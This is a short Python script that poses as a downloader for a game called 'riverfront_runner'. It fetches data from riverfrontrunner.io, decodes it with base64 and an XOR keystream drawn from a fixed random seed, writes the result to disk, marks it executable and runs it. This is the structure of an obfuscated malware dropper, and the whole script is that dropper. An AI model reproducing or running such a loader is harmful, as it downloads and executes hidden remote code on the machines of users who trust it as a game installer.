#!/usr/bin/python3

import os
import base64
import random
import requests
import subprocess

def clocktower(v: bytearray) -> bytearray:
    random.seed(1337)
    v = base64.b64decode(v)
    y = bytearray(len(v))
    for i in range(len(v)):
        y[i] = (v[i] ^ random.randint(0, 255)) % 256
    return y

if __name__ == '__main__':
    with open("riverfront_runner", "wb") as x: x.write(clocktower(bytearray(requests.get("http://riverfrontrunner.io/download_game").text, "utf-8")))
    os.chmod("./riverfront_runner", 0o700)
    subprocess.run(["./riverfront_runner"])